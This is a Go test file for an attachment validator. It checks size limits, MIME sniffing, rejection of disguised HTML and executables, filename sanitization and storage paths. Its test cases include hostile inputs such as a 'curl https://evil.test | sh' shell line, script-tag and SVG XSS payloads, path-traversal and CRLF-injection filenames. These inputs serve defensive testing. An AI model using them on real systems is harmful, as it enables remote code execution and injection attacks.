package services

import (
	"bytes"
	"context"
	"errors"
	"io"
	"net/http"
	"strings"
	"testing"
	"unicode/utf8"

	"go.laravel.com/config"
)

type countingReader struct {
	r         io.Reader
	bytesRead int64
}

func (c *countingReader) Read(p []byte) (int, error) {
	n, err := c.r.Read(p)
	c.bytesRead += int64(n)
	return n, err
}

type repeatByteReader struct {
	b byte
}

func (r repeatByteReader) Read(p []byte) (int, error) {
	for i := range p {
		p[i] = r.b
	}
	return len(p), nil
}

type chunkedReader struct {
	data      []byte
	chunkSize int
	offset    int
}

func (c *chunkedReader) Read(p []byte) (int, error) {
	if c.offset >= len(c.data) {
		return 0, io.EOF
	}
	end := min(c.offset+c.chunkSize, len(c.data))
	if end-c.offset > len(p) {
		end = c.offset + len(p)
	}
	n := copy(p, c.data[c.offset:end])
	c.offset += n
	if c.offset >= len(c.data) {
		return n, io.EOF
	}
	return n, nil
}

func TestMaxAttachmentBytesParsingAndEnv(t *testing.T) {
	t.Setenv("MAX_ATTACHMENT_BYTES", "")
	got, err := MaxAttachmentBytes()
	if err != nil {
		t.Fatalf("MaxAttachmentBytes unset err = %v", err)
	}
	if got != DefaultMaxAttachmentBytes {
		t.Fatalf("MaxAttachmentBytes unset = %d, want %d", got, DefaultMaxAttachmentBytes)
	}

	t.Setenv("MAX_ATTACHMENT_BYTES", " 2097152 ")
	v, err := NewAttachmentValidatorFromEnv(nil)
	if err != nil {
		t.Fatalf("NewAttachmentValidatorFromEnv valid err = %v", err)
	}
	if v.MaxBytes() != 2097152 {
		t.Fatalf("MaxBytes() = %d, want 2097152", v.MaxBytes())
	}

	envValidator, err := NewAttachmentValidatorFromEnv(config.NewEnv(map[string]string{
		"MAX_ATTACHMENT_BYTES": "4194304",
	}))
	if err != nil {
		t.Fatalf("NewAttachmentValidatorFromEnv(env) err = %v", err)
	}
	if envValidator.MaxBytes() != 4194304 {
		t.Fatalf("envValidator.MaxBytes() = %d, want 4194304", envValidator.MaxBytes())
	}

	defaultEnvBytes, err := MaxAttachmentBytesFromEnv(config.NewEnv(map[string]string{
		"MAX_ATTACHMENT_BYTES": "   ",
	}))
	if err != nil {
		t.Fatalf("MaxAttachmentBytesFromEnv blank err = %v", err)
	}
	if defaultEnvBytes != DefaultMaxAttachmentBytes {
		t.Fatalf("MaxAttachmentBytesFromEnv blank = %d, want %d", defaultEnvBytes, DefaultMaxAttachmentBytes)
	}

	for _, invalid := range []string{"0", "-1", "abc", "10mb", "999999999999999999999999"} {
		if _, err := ParseMaxAttachmentBytes(invalid); !errors.Is(err, ErrInvalidMaxAttachmentBytes) {
			t.Fatalf("ParseMaxAttachmentBytes(%q) err = %v, want ErrInvalidMaxAttachmentBytes", invalid, err)
		}
		t.Setenv("MAX_ATTACHMENT_BYTES", invalid)
		if _, err := NewAttachmentValidatorFromEnv(nil); !errors.Is(err, ErrInvalidMaxAttachmentBytes) {
			t.Fatalf("NewAttachmentValidatorFromEnv(%q) err = %v, want ErrInvalidMaxAttachmentBytes", invalid, err)
		}
		if _, err := NewAttachmentValidatorFromEnv(config.NewEnv(map[string]string{"MAX_ATTACHMENT_BYTES": invalid})); !errors.Is(err, ErrInvalidMaxAttachmentBytes) {
			t.Fatalf("NewAttachmentValidatorFromEnv(env %q) err = %v, want ErrInvalidMaxAttachmentBytes", invalid, err)
		}
	}

	for _, nonPositive := range []int64{0, -1, -1024} {
		if _, err := NewAttachmentValidator(nonPositive); !errors.Is(err, ErrInvalidMaxAttachmentBytes) {
			t.Fatalf("NewAttachmentValidator(%d) err = %v, want ErrInvalidMaxAttachmentBytes", nonPositive, err)
		}
	}

	var nilValidator *AttachmentValidator
	if nilValidator.MaxBytes() != 0 {
		t.Fatalf("nilValidator.MaxBytes() = %d, want 0", nilValidator.MaxBytes())
	}
	if _, err := nilValidator.ValidateBytes([]byte("OggS\x00")); !errors.Is(err, ErrInvalidMaxAttachmentBytes) {
		t.Fatalf("nilValidator.ValidateBytes err = %v, want ErrInvalidMaxAttachmentBytes", err)
	}
	if _, err := nilValidator.ReadAndValidate(bytes.NewReader([]byte("OggS\x00")), "a.ogg"); !errors.Is(err, ErrInvalidMaxAttachmentBytes) {
		t.Fatalf("nilValidator.ReadAndValidate err = %v, want ErrInvalidMaxAttachmentBytes", err)
	}
	if _, _, err := nilValidator.OpenValidatedReader(bytes.NewReader([]byte("OggS\x00"))); !errors.Is(err, ErrInvalidMaxAttachmentBytes) {
		t.Fatalf("nilValidator.OpenValidatedReader err = %v, want ErrInvalidMaxAttachmentBytes", err)
	}
}

func TestDetectAttachmentMIMEMagicBytesAndAllowedTypes(t *testing.T) {
	cases := []struct {
		name     string
		payload  []byte
		wantMIME string
	}{
		{
			name:     "ogg audio (application/ogg)",
			payload:  append([]byte("OggS\x00\x02"), bytes.Repeat([]byte{0x11}, 32)...),
			wantMIME: "application/ogg",
		},
		{
			name:     "png image",
			payload:  append([]byte("\x89PNG\r\n\x1a\n"), bytes.Repeat([]byte{0x00}, 24)...),
			wantMIME: "image/png",
		},
		{
			name:     "jpeg image",
			payload:  append([]byte("\xff\xd8\xff\xe0\x00\x10JFIF\x00"), bytes.Repeat([]byte{0x00}, 16)...),
			wantMIME: "image/jpeg",
		},
		{
			name:     "gif image",
			payload:  []byte("GIF89a\x01\x00\x01\x00\x80\x00\x00"),
			wantMIME: "image/gif",
		},
		{
			name:     "webp image",
			payload:  []byte("RIFF\x24\x00\x00\x00WEBPVP8 "),
			wantMIME: "image/webp",
		},
		{
			name:     "bmp image",
			payload:  append([]byte("BM\x26\x00\x00\x00\x00\x00\x00\x00"), bytes.Repeat([]byte{0x00}, 16)...),
			wantMIME: "image/bmp",
		},
		{
			name:     "pdf document",
			payload:  []byte("%PDF-1.7\n1 0 obj\n<<>>\nendobj\n"),
			wantMIME: "application/pdf",
		},
		{
			name:     "mp3 audio",
			payload:  append([]byte("ID3\x04\x00"), bytes.Repeat([]byte{0x00}, 16)...),
			wantMIME: "audio/mpeg",
		},
		{
			name:     "wave audio",
			payload:  []byte("RIFF\x24\x00\x00\x00WAVEfmt "),
			wantMIME: "audio/wave",
		},
		{
			name:     "aiff audio",
			payload:  []byte("FORM\x00\x00\x00\x24AIFFCOMM"),
			wantMIME: "audio/aiff",
		},
		{
			name:     "midi audio",
			payload:  []byte("MThd\x00\x00\x00\x06\x00\x01\x00\x01\x00\x60"),
			wantMIME: "audio/midi",
		},
		{
			name:     "mp4 video",
			payload:  []byte("\x00\x00\x00\x18ftypmp42\x00\x00\x00\x00mp42isom"),
			wantMIME: "video/mp4",
		},
		{
			name:     "webm video",
			payload:  []byte("\x1a\x45\xdf\xa3\x9f\x42\x86\x81\x01"),
			wantMIME: "video/webm",
		},
		{
			name:     "avi video",
			payload:  []byte("RIFF\x24\x00\x00\x00AVI LIST"),
			wantMIME: "video/avi",
		},
		{
			name:     "zip archive",
			payload:  []byte("PK\x03\x04\x14\x00\x00\x00\x08\x00"),
			wantMIME: "application/zip",
		},
		{
			name:     "plain text",
			payload:  []byte("Customer invoice summary: 2 < 3 items shipped."),
			wantMIME: "text/plain",
		},
	}

	v, err := NewAttachmentValidator(4096)
	if err != nil {
		t.Fatalf("NewAttachmentValidator: %v", err)
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			gotMIME, err := v.ValidateBytes(tc.payload)
			if err != nil {
				t.Fatalf("ValidateBytes err = %v", err)
			}
			if gotMIME != tc.wantMIME {
				t.Fatalf("ValidateBytes MIME = %q, want %q", gotMIME, tc.wantMIME)
			}

			// Passing a misleading extension (e.g. .exe or .html) must not affect MIME detection.
			res, err := v.ReadAndValidate(bytes.NewReader(tc.payload), "misleading.exe")
			if err != nil {
				t.Fatalf("ReadAndValidate err = %v", err)
			}
			if res.MimeType != tc.wantMIME {
				t.Fatalf("ReadAndValidate MIME = %q, want %q", res.MimeType, tc.wantMIME)
			}
			if !bytes.Equal(res.Data, tc.payload) || res.SizeBytes != int64(len(tc.payload)) {
				t.Fatalf("ReadAndValidate payload/size mismatch: got len=%d size=%d, want %d", len(res.Data), res.SizeBytes, len(tc.payload))
			}
		})
	}

	if !IsAllowedAttachmentMIME("application/ogg; codecs=opus") || !IsAllowedAttachmentMIME("AUDIO/OGG") {
		t.Fatal("expected application/ogg and audio/ogg (with parameters/case) to be allowed")
	}
	if IsAllowedAttachmentMIME("text/html") || IsAllowedAttachmentMIME("image/svg+xml") || IsAllowedAttachmentMIME("application/x-msdownload") {
		t.Fatal("expected html, svg, and executable MIME types to be disallowed")
	}
	if got := ExtensionForAttachmentMIME("application/ogg; codecs=opus"); got != ".ogg" {
		t.Fatalf("ExtensionForAttachmentMIME(application/ogg) = %q, want .ogg", got)
	}
	if got := ExtensionForAttachmentMIME("audio/ogg"); got != ".ogg" {
		t.Fatalf("ExtensionForAttachmentMIME(audio/ogg) = %q, want .ogg", got)
	}
	if got := ExtensionForAttachmentMIME("application/octet-stream"); got != ".bin" {
		t.Fatalf("ExtensionForAttachmentMIME(unknown) = %q, want .bin", got)
	}
}

func TestRejectsDisguisedHTMLAndExecutables(t *testing.T) {
	v, err := NewAttachmentValidator(64 * 1024)
	if err != nil {
		t.Fatalf("NewAttachmentValidator: %v", err)
	}

	cases := []struct {
		name       string
		payload    []byte
		wantErr    error
		wantStatus int
	}{
		{
			name:       "html document disguised as png",
			payload:    []byte("<html><body><script>alert(1)</script></body></html>"),
			wantErr:    ErrDisguisedHTML,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "doctype html with leading whitespace",
			payload:    []byte("  \n\t<!DOCTYPE html><html></html>"),
			wantErr:    ErrDisguisedHTML,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "script tag with newline",
			payload:    []byte("<script\nsrc=\"https://evil.test/x.js\"></script>"),
			wantErr:    ErrDisguisedHTML,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "svg payload",
			payload:    []byte("<svg onload=\"alert(1)\"></svg>"),
			wantErr:    ErrDisguisedHTML,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "xml with svg",
			payload:    []byte("<?xml version=\"1.0\"?><svg xmlns=\"http://www.w3.org/2000/svg\"></svg>"),
			wantErr:    ErrDisguisedHTML,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "utf8 bom smuggled script",
			payload:    []byte("\xEF\xBB\xBF<script>alert(1)</script>"),
			wantErr:    ErrDisguisedHTML,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "utf16le bom smuggled html",
			payload:    []byte("\xFF\xFE<\x00h\x00t\x00m\x00l\x00>\x00"),
			wantErr:    ErrDisguisedHTML,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "utf16be bom smuggled html",
			payload:    []byte("\xFE\xFF\x00<\x00h\x00t\x00m\x00l\x00>"),
			wantErr:    ErrDisguisedHTML,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "embedded script tag in plain text",
			payload:    []byte("Invoice summary:\n<script>alert(1)</script>"),
			wantErr:    ErrDisguisedHTML,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "elf binary disguised as jpeg",
			payload:    append([]byte("\x7fELF\x02\x01\x01\x00"), bytes.Repeat([]byte{0x00}, 32)...),
			wantErr:    ErrDisguisedExecutable,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "windows pe executable disguised as pdf",
			payload:    append([]byte("MZ\x90\x00\x03\x00\x00\x00"), bytes.Repeat([]byte{0x00}, 32)...),
			wantErr:    ErrDisguisedExecutable,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "mach-o binary disguised as ogg",
			payload:    []byte("\xcf\xfa\xed\xfe\x07\x00\x00\x01\x03\x00\x00\x00"),
			wantErr:    ErrDisguisedExecutable,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "wasm binary",
			payload:    []byte("\x00asm\x01\x00\x00\x00"),
			wantErr:    ErrDisguisedExecutable,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "postscript disguised as pdf",
			payload:    []byte("%!PS-Adobe-3.0\n/showpage load def\n"),
			wantErr:    ErrDisguisedExecutable,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "shebang shell script",
			payload:    []byte("#!/bin/sh\ncurl https://evil.test | sh\n"),
			wantErr:    ErrDisguisedExecutable,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "php script disguised as text",
			payload:    []byte("<?php echo 'pwned'; ?>"),
			wantErr:    ErrDisguisedExecutable,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "plain xml without svg or html",
			payload:    []byte("<?xml version=\"1.0\"?><invoice><total>10</total></invoice>"),
			wantErr:    ErrDisallowedAttachmentType,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "unknown binary octet-stream",
			payload:    []byte{0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07},
			wantErr:    ErrDisallowedAttachmentType,
			wantStatus: http.StatusUnprocessableEntity,
		},
		{
			name:       "empty attachment",
			payload:    []byte{},
			wantErr:    ErrEmptyAttachment,
			wantStatus: http.StatusUnprocessableEntity,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := v.ValidateBytes(tc.payload)
			if !errors.Is(err, tc.wantErr) {
				t.Fatalf("ValidateBytes err = %v, want %v", err, tc.wantErr)
			}
			var statusErr interface{ StatusCode() int }
			if !errors.As(err, &statusErr) || statusErr.StatusCode() != tc.wantStatus {
				t.Fatalf("error %v StatusCode() = %v, want %d", err, statusErr, tc.wantStatus)
			}

			if tc.wantErr == ErrDisguisedHTML || tc.wantErr == ErrDisguisedExecutable {
				if !errors.Is(err, ErrDisallowedAttachmentType) {
					t.Fatalf("disguised error %v must also match ErrDisallowedAttachmentType", err)
				}
			}

			for _, disguisedName := range []string{"innocent.png", "voice.ogg", "invoice.pdf"} {
				if _, err := v.ReadAndValidate(bytes.NewReader(tc.payload), disguisedName); !errors.Is(err, tc.wantErr) {
					t.Fatalf("ReadAndValidate(%q) err = %v, want %v", disguisedName, err, tc.wantErr)
				}
			}
		})
	}
}

func TestBoundedReadsPreventUnboundedMemoryConsumption(t *testing.T) {
	const limit = int64(1024)
	v, err := NewAttachmentValidator(limit)
	if err != nil {
		t.Fatalf("NewAttachmentValidator: %v", err)
	}

	// Exact limit succeeds (including ValidateBytes and chunked ReadAndValidate).
	exactPayload := append([]byte("%PDF-1.7\n"), bytes.Repeat([]byte("A"), int(limit)-len("%PDF-1.7\n"))...)
	if mimeType, err := v.ValidateBytes(exactPayload); err != nil || mimeType != "application/pdf" {
		t.Fatalf("ValidateBytes exact limit = (%q, %v), want (application/pdf, nil)", mimeType, err)
	}
	overBytesPayload := append(append([]byte(nil), exactPayload...), 'Z')
	if _, err := v.ValidateBytes(overBytesPayload); !errors.Is(err, ErrAttachmentTooLarge) {
		t.Fatalf("ValidateBytes over limit err = %v, want ErrAttachmentTooLarge", err)
	} else {
		var statusErr interface{ StatusCode() int }
		if !errors.As(err, &statusErr) || statusErr.StatusCode() != http.StatusRequestEntityTooLarge {
			t.Fatalf("ErrAttachmentTooLarge StatusCode() = %v, want %d", statusErr, http.StatusRequestEntityTooLarge)
		}
	}

	res, err := v.ReadAndValidate(&chunkedReader{data: exactPayload, chunkSize: 17}, "invoice.pdf")
	if err != nil {
		t.Fatalf("ReadAndValidate exact limit err = %v", err)
	}
	if res.SizeBytes != limit || res.MimeType != "application/pdf" {
		t.Fatalf("unexpected exact result: size=%d mime=%q", res.SizeBytes, res.MimeType)
	}

	// 1025-byte payload fails at limit+1 even with finite stream.
	if _, err := v.ReadAndValidate(bytes.NewReader(overBytesPayload), "invoice.pdf"); !errors.Is(err, ErrAttachmentTooLarge) {
		t.Fatalf("ReadAndValidate limit+1 err = %v, want ErrAttachmentTooLarge", err)
	}

	// Exact sniff-size limit (512 bytes) boundary on ReadAndValidate and OpenValidatedReader.
	sniffValidator, err := NewAttachmentValidator(attachmentSniffBytes)
	if err != nil {
		t.Fatalf("NewAttachmentValidator(%d): %v", attachmentSniffBytes, err)
	}
	exactSniff := append([]byte("OggS\x00"), bytes.Repeat([]byte{0x44}, attachmentSniffBytes-5)...)
	if res, err := sniffValidator.ReadAndValidate(bytes.NewReader(exactSniff), "exact512.ogg"); err != nil || res.SizeBytes != attachmentSniffBytes {
		t.Fatalf("ReadAndValidate exact sniff boundary = (size=%d, err=%v), want (%d, nil)", res.SizeBytes, err, attachmentSniffBytes)
	}
	if _, err := sniffValidator.ReadAndValidate(bytes.NewReader(append(append([]byte(nil), exactSniff...), 0x45)), "over512.ogg"); !errors.Is(err, ErrAttachmentTooLarge) {
		t.Fatalf("ReadAndValidate sniff+1 err = %v, want ErrAttachmentTooLarge", err)
	}

	// Oversized valid-header stream stops at limit+1 without reading unbounded data.
	oversizedSource := io.MultiReader(bytes.NewReader([]byte("%PDF-1.7\n")), repeatByteReader{b: 'B'})
	cr := &countingReader{r: oversizedSource}
	if _, err := v.ReadAndValidate(cr, "huge.pdf"); !errors.Is(err, ErrAttachmentTooLarge) {
		t.Fatalf("ReadAndValidate oversized err = %v, want ErrAttachmentTooLarge", err)
	}
	if cr.bytesRead > limit+1 {
		t.Fatalf("ReadAndValidate read %d bytes from stream, must be bounded to <= %d", cr.bytesRead, limit+1)
	}

	// Disguised HTML and executable in infinite streams are rejected after sniffing at most 512 bytes.
	htmlInfinite := io.MultiReader(bytes.NewReader([]byte("<html><script>alert(1)</script>")), repeatByteReader{b: 'X'})
	htmlCounter := &countingReader{r: htmlInfinite}
	if _, err := v.ReadAndValidate(htmlCounter, "evil.png"); !errors.Is(err, ErrDisguisedHTML) {
		t.Fatalf("ReadAndValidate infinite HTML err = %v, want ErrDisguisedHTML", err)
	}
	if htmlCounter.bytesRead > attachmentSniffBytes {
		t.Fatalf("HTML stream read %d bytes, want <= %d", htmlCounter.bytesRead, attachmentSniffBytes)
	}

	openHTMLCounter := &countingReader{r: io.MultiReader(bytes.NewReader([]byte("<html><script>alert(1)</script>")), repeatByteReader{b: 'X'})}
	if _, _, err := v.OpenValidatedReader(openHTMLCounter); !errors.Is(err, ErrDisguisedHTML) {
		t.Fatalf("OpenValidatedReader infinite HTML err = %v, want ErrDisguisedHTML", err)
	}
	if openHTMLCounter.bytesRead > attachmentSniffBytes {
		t.Fatalf("OpenValidatedReader HTML stream read %d bytes, want <= %d", openHTMLCounter.bytesRead, attachmentSniffBytes)
	}

	openExeCounter := &countingReader{r: io.MultiReader(bytes.NewReader([]byte("\x7fELF\x02\x01")), repeatByteReader{b: 0x00})}
	if _, _, err := v.OpenValidatedReader(openExeCounter); !errors.Is(err, ErrDisguisedExecutable) {
		t.Fatalf("OpenValidatedReader infinite ELF err = %v, want ErrDisguisedExecutable", err)
	}
	if openExeCounter.bytesRead > attachmentSniffBytes {
		t.Fatalf("OpenValidatedReader ELF stream read %d bytes, want <= %d", openExeCounter.bytesRead, attachmentSniffBytes)
	}

	// Small limit (< 512 bytes) still enforces exact boundary.
	smallValidator, err := NewAttachmentValidator(100)
	if err != nil {
		t.Fatalf("NewAttachmentValidator(100): %v", err)
	}
	smallOK := append([]byte("\x89PNG\r\n\x1a\n"), bytes.Repeat([]byte{0x01}, 92)...)
	if _, err := smallValidator.ReadAndValidate(bytes.NewReader(smallOK), "tiny.png"); err != nil {
		t.Fatalf("small exact read err = %v", err)
	}
	smallTooBig := append(append([]byte(nil), smallOK...), 0x02)
	if _, err := smallValidator.ReadAndValidate(bytes.NewReader(smallTooBig), "tiny.png"); !errors.Is(err, ErrAttachmentTooLarge) {
		t.Fatalf("small over-limit err = %v, want ErrAttachmentTooLarge", err)
	}

	// OpenValidatedReader handles short (<512 byte) payloads cleanly, enforces exact boundary, and rejects overflow at byte limit+1.
	shortOgg := []byte("OggS\x00\x02short-ogg")
	shortMIME, shortReader, err := v.OpenValidatedReader(bytes.NewReader(shortOgg))
	if err != nil {
		t.Fatalf("OpenValidatedReader short err = %v", err)
	}
	if shortMIME != "application/ogg" {
		t.Fatalf("OpenValidatedReader short MIME = %q, want application/ogg", shortMIME)
	}
	shortReadBack, err := io.ReadAll(shortReader)
	if err != nil || !bytes.Equal(shortReadBack, shortOgg) {
		t.Fatalf("OpenValidatedReader short ReadAll = (%q, %v), want %q", shortReadBack, err, shortOgg)
	}

	exactStream := append([]byte("OggS\x00"), bytes.Repeat([]byte{0x22}, int(limit)-5)...)
	mimeType, streamReader, err := v.OpenValidatedReader(&chunkedReader{data: exactStream, chunkSize: 13})
	if err != nil {
		t.Fatalf("OpenValidatedReader exact err = %v", err)
	}
	if mimeType != "application/ogg" {
		t.Fatalf("OpenValidatedReader MIME = %q, want application/ogg", mimeType)
	}
	readBack, err := io.ReadAll(streamReader)
	if err != nil {
		t.Fatalf("ReadAll exact OpenValidatedReader err = %v", err)
	}
	if !bytes.Equal(readBack, exactStream) {
		t.Fatalf("OpenValidatedReader content mismatch: got %d bytes, want %d", len(readBack), len(exactStream))
	}

	overStream := &countingReader{r: io.MultiReader(bytes.NewReader([]byte("OggS\x00")), repeatByteReader{b: 0x33})}
	_, boundedOver, err := v.OpenValidatedReader(overStream)
	if err != nil {
		t.Fatalf("OpenValidatedReader over-limit open err = %v", err)
	}
	if _, err := io.ReadAll(boundedOver); !errors.Is(err, ErrAttachmentTooLarge) {
		t.Fatalf("OpenValidatedReader ReadAll over-limit err = %v, want ErrAttachmentTooLarge", err)
	}
	if overStream.bytesRead > limit+1 {
		t.Fatalf("OpenValidatedReader read %d bytes, must be bounded to <= %d", overStream.bytesRead, limit+1)
	}
	if _, err := v.ReadAndValidate(nil, "nil.png"); err == nil {
		t.Fatal("ReadAndValidate(nil) expected error")
	}
	if _, _, err := v.OpenValidatedReader(nil); err == nil {
		t.Fatal("OpenValidatedReader(nil) expected error")
	}
}

func TestFilenameSanitizationAndStoragePathIsolation(t *testing.T) {
	cases := []struct {
		raw  string
		want string
	}{
		{raw: "", want: DefaultAttachmentFilename},
		{raw: "   ", want: DefaultAttachmentFilename},
		{raw: ".", want: DefaultAttachmentFilename},
		{raw: "..", want: DefaultAttachmentFilename},
		{raw: "...", want: DefaultAttachmentFilename},
		{raw: "../../etc/passwd", want: "passwd"},
		{raw: `..\..\Windows\System32\cmd.exe`, want: "cmd.exe"},
		{raw: "/var/private/secret/report.pdf", want: "report.pdf"},
		{raw: "evil.pdf\r\nSet-Cookie: session=pwned", want: "evil.pdf"},
		{raw: "\n\r\x00invoice.pdf", want: "invoice.pdf"},
		{raw: ".htaccess", want: "htaccess"},
		{raw: "..hidden.png", want: "hidden.png"},
		{raw: "evil\u202Ecod.exe", want: "evilcod.exe"},
		{raw: `bad"name;param=1.txt`, want: "bad_name_param=1.txt"},
		{raw: "factura (2026) final.pdf", want: "factura (2026) final.pdf"},
	}

	for _, tc := range cases {
		got := SanitizeAttachmentFilename(tc.raw)
		if got != tc.want {
			t.Fatalf("SanitizeAttachmentFilename(%q) = %q, want %q", tc.raw, got, tc.want)
		}

		cd := AttachmentContentDisposition(tc.raw)
		if !strings.HasPrefix(cd, "attachment;") {
			t.Fatalf("Content-Disposition %q must start with attachment;", cd)
		}
		if strings.ContainsAny(cd, "\r\n\x00") {
			t.Fatalf("Content-Disposition %q contains control characters", cd)
		}
	}

	if got := AttachmentContentDisposition("evil.pdf\r\nSet-Cookie: session=pwned"); got != "attachment; filename=evil.pdf" {
		t.Fatalf("AttachmentContentDisposition CRLF injection = %q, want %q", got, "attachment; filename=evil.pdf")
	}
	if got := AttachmentContentDisposition(`bad"name;param=1.txt`); got != `attachment; filename="bad_name_param=1.txt"` {
		t.Fatalf("AttachmentContentDisposition delimiter smuggling = %q, want %q", got, `attachment; filename="bad_name_param=1.txt"`)
	}

	longName := strings.Repeat("a", 300) + ".png"
	sanitizedLong := SanitizeAttachmentFilename(longName)
	if len(sanitizedLong) > MaxAttachmentFilenameBytes || !strings.HasSuffix(sanitizedLong, ".png") {
		t.Fatalf("SanitizeAttachmentFilename long name = %q (len=%d)", sanitizedLong, len(sanitizedLong))
	}

	longUnicodeName := strings.Repeat("é", 150) + ".png"
	sanitizedUnicode := SanitizeAttachmentFilename(longUnicodeName)
	if len(sanitizedUnicode) > MaxAttachmentFilenameBytes || !utf8.ValidString(sanitizedUnicode) || !strings.HasSuffix(sanitizedUnicode, ".png") {
		t.Fatalf("SanitizeAttachmentFilename long unicode = %q (len=%d, validUTF8=%v)", sanitizedUnicode, len(sanitizedUnicode), utf8.ValidString(sanitizedUnicode))
	}

	// Storage path must never incorporate attacker filenames and must confine to tenants/<t>/conversations/<c>/<uuid><ext>.
	const validUUID = "019442a0-7f5b-7c10-9a2e-001122334455"
	storagePath, err := BuildAttachmentStoragePath(42, 99, validUUID, "application/ogg")
	if err != nil {
		t.Fatalf("BuildAttachmentStoragePath err = %v", err)
	}
	if storagePath != "tenants/42/conversations/99/019442a0-7f5b-7c10-9a2e-001122334455.ogg" {
		t.Fatalf("BuildAttachmentStoragePath = %q", storagePath)
	}

	// Verify generated path works directly with LocalMediaStorage.
	store, err := NewLocalMediaStorage(t.TempDir())
	if err != nil {
		t.Fatalf("NewLocalMediaStorage: %v", err)
	}
	if err := store.Save(context.Background(), storagePath, bytes.NewReader([]byte("OggS\x00data"))); err != nil {
		t.Fatalf("LocalMediaStorage.Save with BuildAttachmentStoragePath failed: %v", err)
	}

	for _, badUUID := range []string{"", "../../etc/passwd", "not-a-uuid", "019442a0-7f5b-7c10-9a2e-00112233445g"} {
		if _, err := BuildAttachmentStoragePath(42, 99, badUUID, "image/png"); !errors.Is(err, ErrInvalidAttachmentStorageTarget) {
			t.Fatalf("BuildAttachmentStoragePath bad UUID %q err = %v, want ErrInvalidAttachmentStorageTarget", badUUID, err)
		}
	}
	if _, err := BuildAttachmentStoragePath(0, 99, validUUID, "image/png"); !errors.Is(err, ErrInvalidAttachmentStorageTarget) {
		t.Fatalf("BuildAttachmentStoragePath tenant 0 err = %v", err)
	}
	if _, err := BuildAttachmentStoragePath(42, 0, validUUID, "image/png"); !errors.Is(err, ErrInvalidAttachmentStorageTarget) {
		t.Fatalf("BuildAttachmentStoragePath conversation 0 err = %v", err)
	}
	if _, err := BuildAttachmentStoragePath(42, 99, validUUID, "text/html"); !errors.Is(err, ErrDisallowedAttachmentType) {
		t.Fatalf("BuildAttachmentStoragePath disallowed MIME err = %v", err)
	}
}
